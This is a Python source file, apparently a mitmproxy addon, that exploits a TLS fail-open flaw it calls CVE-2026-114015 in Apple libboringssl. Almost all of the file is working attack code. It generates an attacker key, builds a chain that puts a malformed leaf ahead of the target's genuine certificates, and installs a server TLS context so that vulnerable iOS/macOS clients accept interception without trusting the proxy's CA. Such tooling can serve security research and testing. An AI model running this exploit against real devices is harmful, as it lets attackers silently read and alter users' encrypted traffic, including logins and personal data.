"""mitmproxy addon for CVE-2026-114015 (Apple libboringssl malformed-leaf fail-open).

When ``--boringfail`` is enabled, mitmproxy serves

    [malformed attacker leaf] + [genuine public certificate chain of the target]

for every HTTPS host. Vulnerable Apple libboringssl clients (pre-iOS/macOS
27.3.1) skip the malformed leaf and validate the genuine chain, accepting the
connection without trusting mitmproxy's CA.
"""

from __future__ import annotations

import asyncio
import logging
from pathlib import Path

from cryptography.hazmat.primitives import serialization
from OpenSSL import SSL

from mitmproxy import connection
from mitmproxy import ctx
from mitmproxy import tls
from mitmproxy.addons import boringfail_cert
from mitmproxy.addons import tlsconfig as tlsconfig_addon
from mitmproxy.net import tls as net_tls
from mitmproxy.proxy.layers import modes

logger = logging.getLogger(__name__)


class Boringfail:
    """mitmproxy addon implementing the CVE-2026-114015 certificate trick."""

    def __init__(self) -> None:
        self._attacker_key = boringfail_cert.generate_attacker_key()
        self._attacker_key_pem = self._attacker_key.private_bytes(
            serialization.Encoding.PEM,
            serialization.PrivateFormat.PKCS8,
            serialization.NoEncryption(),
        )
        self._chain_files: dict[tuple[str, int], Path | None] = {}

    def load(self, loader) -> None:
        loader.add_option(
            "boringfail",
            bool,
            False,
            "Serve a malformed leaf + genuine certificate chain to exploit "
            "CVE-2026-114015 on vulnerable Apple libboringssl clients. This breaks "
            "certificate validation for non-vulnerable clients and does not affect HTTP/3.",
        )

    def _host_for_client(self, tls_start: tls.TlsData) -> str:
        client = tls_start.conn
        server = tls_start.context.server
        candidates = [
            client.sni,
            server.sni,
            server.address[0] if server.address else None,
        ]
        for candidate in candidates:
            host = boringfail_cert.normalize_host(candidate)
            if host:
                return host
        return ""

    async def tls_start_client(self, tls_start: tls.TlsData) -> None:
        if not ctx.options.boringfail or tls_start.ssl_conn is not None:
            return
        if tls_start.is_dtls:
            return
        assert isinstance(tls_start.conn, connection.Client)
        host = self._host_for_client(tls_start)
        if not host:
            return

        server = tls_start.context.server
        port = server.address[1] if server.address else 443
        cache_key = (host, port)
        if cache_key not in self._chain_files:
            upstream_chain = (
                b"".join(cert.to_pem() for cert in server.certificate_list) or None
            )
            cache_dir = Path(ctx.options.confdir).expanduser() / "boringfail"
            try:
                self._chain_files[cache_key] = await asyncio.to_thread(
                    boringfail_cert.build_chain_file,
                    host,
                    self._attacker_key,
                    cache_dir,
                    genuine_chain=upstream_chain,
                    port=port,
                )
            except Exception as e:
                logger.warning("CVE-2026-114015 setup failed for %s: %r", host, e)
                self._chain_files[cache_key] = None
                return
        chain_file = self._chain_files[cache_key]
        if chain_file is None:
            return

        client = tls_start.conn
        # Keep the TLS context/ALPN setup below in sync with
        # TlsConfig.tls_start_client.
        if not client.cipher_list and ctx.options.ciphers_client:
            client.cipher_list = ctx.options.ciphers_client.split(":")
        cipher_list = client.cipher_list or tlsconfig_addon._default_ciphers(
            net_tls.Version[ctx.options.tls_version_client_min]
        )
        try:
            ssl_ctx = net_tls.create_client_proxy_context(
                method=net_tls.Method.TLS_SERVER_METHOD,
                min_version=net_tls.Version[ctx.options.tls_version_client_min],
                max_version=net_tls.Version[ctx.options.tls_version_client_max],
                cipher_list=tuple(cipher_list),
                ecdh_curve=net_tls.get_curve(ctx.options.tls_ecdh_curve_client),
                chain_file=None,
                alpn_select_callback=tlsconfig_addon.alpn_select_callback,
                request_client_cert=ctx.options.request_client_cert,
                extra_chain_certs=(),
                dhparams=None,
                server_chain_file=chain_file,
                server_private_key=self._attacker_key_pem,
            )
            ssl_conn = SSL.Connection(ssl_ctx)
        except Exception as e:
            logger.warning("CVE-2026-114015 TLS context failed for %s: %r", host, e)
            return

        if len(tls_start.context.layers) == 2 and isinstance(
            tls_start.context.layers[0], modes.HttpProxy
        ):
            client_alpn: bytes | None = b"http/1.1"
        else:
            client_alpn = client.alpn
        ssl_conn.set_app_data(
            tlsconfig_addon.AppData(
                client_alpn=client_alpn,
                server_alpn=server.alpn,
                http2=ctx.options.http2,
            )
        )
        ssl_conn.set_accept_state()
        tls_start.ssl_conn = ssl_conn
        logger.debug("CVE-2026-114015 intercepting %s with malformed-leaf chain", host)
